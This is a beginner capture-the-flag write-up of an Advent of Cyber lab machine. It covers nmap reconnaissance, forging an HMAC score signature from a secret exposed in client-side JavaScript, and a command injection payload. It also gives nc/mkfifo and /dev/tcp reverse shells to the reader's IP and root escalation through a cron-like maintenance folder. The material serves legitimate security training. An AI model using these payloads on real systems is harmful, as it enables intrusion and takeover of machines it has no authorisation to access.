# SQ1: The Unwinnable Game Write-up

![Picture of the room](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/00_Room.png)

Finally, Advent of Cyber 2026 is here! I've been very exited for this, as I missed last year's one. Even though the main rooms are pretty easy and only walkthroughs, I still enjoy the spirit! 
However, the side quests are the ones I am more excited about, as they are CTF challenges. I'll try to make a write-up for every of the side quests until I myself get stuck (I've heard they are getting really challenging), so look forward for it

**As Advent of Cyber is mostly meant for beginners, I'll try to explain everything beginner friendly**

Boot up your machines and let's win the unwinnable game!

## Reconnaissance

This is a boot2root machine, so we will likely be following everything a pentester would do. The first step would be Reconnaissance (and enumeration). We first want to gather information about the target before we jump into exploiting. 

Usually, you start with a nmap scan, like this one

```bash
nmap -sC -sV TARGET_IP
```
> The `-sC` flag will run basic scripts from the nmap scripting engine (NSE), which sometimes finds additional information about a service and perhaps a weakness/vulnerability. The `-sV` flag on the other hand tries to figure out the version of the running service

We scanned for open ports that might run something that could give us a foothold. Please look at the Nmap result

![Nmap scan](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/01_Nmap-scan.png)
> I had to cut the script results from nmap as the output was kinda lengthy, for this room, I'd suggest you just use `-sV`, it's faster

We can visit this page through our browser, as the Port runs HTTP. Im talking about port `31337`, so enter this link
-> `http://TARGET_IP:31337`

![The website](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/02_Ransom-portal.png)

Go ahead, play a few rounds, I also got lost for a bit trying to get a score of 4. Now obviously, you can't win the game. It looks like a dead end, but there are plenty of things we could try. In this room, we will investigate the source.

To do this, right click and click on `View Page Source`

![How to open source](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/03_view-source.png)

You will see HTML code! Basically the structure of a web page. Look at the end of the source, you can see some JavaScript files being loaded

![loaded JS](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/04_loaded-scripts.png)

JavaScript (`.js`) makes a website function client sided. We are interested in the `game.js` file, as it's likely to explain how the game works

This might look overwhelming at first, but stay calm. We are only interested in two things here, the first one being the first line of the code

```txt
const SCORE_SECRET = "REDACTED";
```

Every time you can read a "secret" client sided, the devs might've messed up. The other part we are interested in, is this code block

![Code block](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/05_submit-func.png)

I marked some lines of interest. When you approach code you are unfamiliar with, look for function names that might be interesting, and read every line step by step and try to understand it. Here, a HMAC SHA 256 singed message is being generated as a way to make the data the client sends trusted. That would work, if the Signing key **SCORE_SECRET** would be secret. Instead, we can just fake that signature and give us a really high score. 

## Exploitation

Here is how:
1. Open up Burp suite, a tool which intercepts traffic from your browser to the server, and makes you able to modify each package before it arrives at it's destination. Please check out this [room](https://tryhackme.com/room/burpsuitebasics) if you are unfamiliar with burp
2. Write a simple python script which will copy the hmac sha256 signature
```python
import hmac
   
digest = hmac.new(b"yeti-loves-REDACTED", b"100", "sha256").hexdigest()

print(digest)
```
> Here, we are making a signature which tells the server we got 100 points! Copy that value

3. Once Burp started, enable it's proxy feature in the app and in your browser proxy extension. If you did that all correctly, play another round, and you should see this in burp

![Intercepted package](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/06_api-request.png)

4. Now, underneath that package, you should see the request. Go ahead and modify it to look like this:

![Modified package](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/07_modified.png)

5. Click on the orange Forward button, and you should see another package in Burp which want's to redirect you to the `/vault` page. Forward that as well


Now just check your browser, and you should see this

![The Vault](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/08_Game-won.png)

Congratulations, you got your first flag! :D

## Initial access

This page is our entry to the target machine, as there is a very common vulnerability here. Maybe you already know it or heard about it.

Do you see that input form there, we could enter something unexpected and gain foothold if our input isn't being sanitized before being sent to the server. One thing I like to try is **Command injection**. As the name suggests, we inject code to a normal function on the web page. 

The proof of concept (PoC) would be
-> `legit_input; whoami`

If we see a result which shows the name of the user that runs this page on the target machine, it's vulnerable to command injection

![Command Injection](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/09_Command-inj.png)

Bingo! 

Now to get a foothold, we need to establish a reverse shell. We can do that with a command which will try to connect back to a port on our machine, and our machine will listen and wait for a connection on that port. Once the connection comes, we are connected to the machine and can execute commands. This leads to remote code execution

Follow these steps:
1. On your Attack box, make a listener to wait for a connection on a specified port
   -> `nc -lvnp 4444`
2. On the vulnerable field input on the website, enter the following payload
   -> `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc YOUR_IP 4444 >/tmp/f`

That's all, congrats again, you achieved remote code execution

![RCE](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/10_RCE.png)

Now, once you got the flag, change back to `relay-app/`. I wanted to take a look at `app.py`, maybe there is more going on in the backend of the website. 

![RCE](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/11_app-py.png)

Every time you find a script on a machine, you should investigate it. Check the permissions of the script with `ls -la`, if you notice that the script runs as another user, and you can modify it, you'll get access to that user account (You enter the same command form before). 

In this case, the script is from the same relay user, but that directory is still interesting

![Cypher stream directory](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/12_cypher-stream.png)

We can read a python script owned by root. If we understand what it does, we can maybe find a way to exploit it to get root access

## Privilege escalation

We look at `keygen.py` first, as we have full permissions for this file. 

![Keygen.py](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/13_Keygen.png)

By the looks of it, this file generates the password for another user. I checked the `/home` directory and saw there is a user called `operator`. This must mean, this script generates the password for the operator user

We execute the script and switch to the operator user
1. `python3 keygen.py`
2. `su operator'

![Operator user](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/14_Operator.png)
> Please, ignore that `script.sh` file for now, you probably wont have it there :-)

In the README file, we get following information

```txt
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

The `relay-maintenance-runner.py` owned by root is responsible for this and does exactly that

![Relay maintenance](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/15_maintenance.png)

I marked the interesting aspects of the code, also as you can see, it runs every 3 seconds without ever stopping. So every 3 seconds, whatever we put there gets executed **by root**

We want to be root, it has the highest privileges on a linux system.

For that, we write a simple shell script, which will connect back to another listener we establish on our machine. That's the same thing we did before to get remote code execution. 

Here is the walkthrough
1. Start another listener `nc -lvnp 6666`
2. Create a script in your home directory (Honestly, you could also do it in the maintenance folder)
```bash
cat >> script.sh<< EOF
#!/bin/bash
bash -i >& /dev/tcp/YOUR_IP/6666 0>&1
EOF
```

3. And finally, move it to `maintenance/`
   -> `cp script.sh maintenance/`

You just pwned the machine!

![Root flag](/Easy_rooms/The-Unwinnable-Game(AoC_2026)/Screenshots/16_pwned.png)

## Conclusion

We manipulated a client sided score value to get access to a page we shouldn't get access to. On that page, we exploited a command injection vulnerability. Once we achieved remote code execution, we were able to escalate our privileges to the operator user, and from that user we got root access. 

I hope, if you are a beginner, that you learned something new. I also hope everyone who read to the end was able to follow along. Thanks so much for reading all the way to the end, I hope you liked this detailed write-up

